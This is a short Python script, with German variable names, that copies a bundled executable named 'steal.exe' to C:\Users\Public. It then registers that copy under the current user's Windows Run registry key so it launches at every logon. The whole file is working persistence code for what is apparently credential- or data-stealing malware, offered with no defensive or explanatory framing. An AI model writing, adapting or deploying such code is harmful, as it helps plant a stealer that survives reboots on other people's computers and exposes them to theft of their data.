import winreg as reg
import os
import shutil

def copy_program():
    source = os.path.join(os.path.dirname(__file__), "steal.exe")

    ziel = r"C:\Users\Public\steal.exe"



    shutil.copy(source, ziel)

    return ziel


def add_to_autostart(programm_pfad):
    key = reg.HKEY_CURRENT_USER
    key_value = r"Software\Microsoft\Windows\CurrentVersion\Run"

    open_key = reg.OpenKey(
        key,
        key_value,
        0,
        reg.KEY_ALL_ACCESS
    )

    reg.SetValueEx(
        open_key,
        "steal",
        0,
        reg.REG_SZ,
        programm_pfad
    )

    reg.CloseKey(open_key)


if __name__ == "__main__":
    pfad = copy_program()
    add_to_autostart(pfad)

